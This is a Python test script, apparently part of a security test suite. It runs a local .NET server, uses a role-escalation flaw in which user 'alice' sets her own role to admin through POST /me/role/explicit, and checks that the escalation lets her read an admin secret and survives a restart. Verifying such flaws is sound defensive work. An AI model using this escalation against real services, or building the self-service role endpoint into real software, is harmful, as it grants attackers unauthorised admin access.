#!/usr/bin/env python3
"""Persistence check: exploit a file-backed role store, terminate the server, restart, and
verify the escalated admin role survives. Synthetic/inert; loopback only."""

import argparse
import os
import subprocess
import sys
import time
import urllib.error
import urllib.request
from datetime import datetime, timezone
from pathlib import Path

from matrix import CANARY, request


def fetch(base, path):
    try:
        with urllib.request.urlopen(base + path, timeout=2) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except (urllib.error.HTTPError, urllib.error.URLError, TimeoutError, OSError):
        return None, None


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--dotnet", required=True)
    parser.add_argument("--dotnet-root", required=True)
    parser.add_argument("--dll", required=True)
    parser.add_argument("--tfm", required=True)
    parser.add_argument("--port", type=int, required=True)
    parser.add_argument("--state-file", required=True)
    parser.add_argument("--server-log", required=True)
    args = parser.parse_args()

    passed = 0
    failed = 0

    def check(name, condition):
        nonlocal passed, failed
        if condition:
            passed += 1
            print(f"CHECK {name}: PASS")
        else:
            failed += 1
            print(f"CHECK {name}: FAIL")

    base = f"http://127.0.0.1:{args.port}"
    state_path = Path(args.state_file)
    if state_path.exists():
        state_path.unlink()

    env = os.environ.copy()
    env["PROBE_PORT"] = str(args.port)
    env["DOTNET_ROOT"] = args.dotnet_root
    env["DOTNET_CLI_TELEMETRY_OPTOUT"] = "1"
    env["DOTNET_NOLOGO"] = "1"
    env["ASPNETCORE_ENVIRONMENT"] = "Production"

    command = [args.dotnet, args.dll, "--state-file", str(state_path)]

    def start_and_wait():
        log_handle = open(args.server_log, "a", encoding="utf-8")
        process = subprocess.Popen(command, stdout=log_handle, stderr=subprocess.STDOUT, env=env)
        for _ in range(120):
            if process.poll() is not None:
                break
            status, _ = fetch(base, "/version")
            if status == 200:
                return process, log_handle
            time.sleep(0.25)
        log_handle.close()
        raise RuntimeError(f"server did not become ready; rc={process.poll()}")

    def stop(process, log_handle):
        if process.poll() is None:
            process.terminate()
            try:
                process.wait(timeout=5)
            except subprocess.TimeoutExpired:
                process.kill()
                process.wait(timeout=5)
        log_handle.close()

    print(f"UTC={datetime.now(timezone.utc).strftime('%Y-%m-%dT%H:%M:%SZ')}")
    print(f"TFM={args.tfm} PORT={args.port} STATE_FILE={state_path}")
    print("== FIRST PROCESS ==")
    process, log_handle = start_and_wait()
    try:
        status, body = request(base, "GET", "/state")
        check("first-state-alice-member", status == 200 and "alice=member" in body)
        status, body = request(base, "GET", "/admin/secret", caller="alice")
        check("first-pre-escalation-403", status == 403)
        status, body = request(base, "POST", "/me/role/explicit", {"role": "admin"}, caller="alice")
        check("first-exploit-200", status == 200 and "role=admin" in body)
        status, body = request(base, "GET", "/admin/secret", caller="alice")
        check("first-admin-secret-200", status == 200 and CANARY in body)
    finally:
        stop(process, log_handle)

    print("== SECOND PROCESS (same state file) ==")
    process, log_handle = start_and_wait()
    try:
        status, body = request(base, "GET", "/state")
        check("second-state-alice-admin", status == 200 and "alice=admin" in body)
        status, body = request(base, "GET", "/me", caller="alice")
        check("second-me-admin", status == 200 and "claim_role=admin" in body and "store_role=admin" in body)
        status, body = request(base, "GET", "/admin/secret", caller="alice")
        check("second-admin-secret-200", status == 200 and CANARY in body)
    finally:
        stop(process, log_handle)

    print(f"SUMMARY suite=persistence mode={args.tfm} passed={passed} failed={failed}")
    return 0 if failed == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
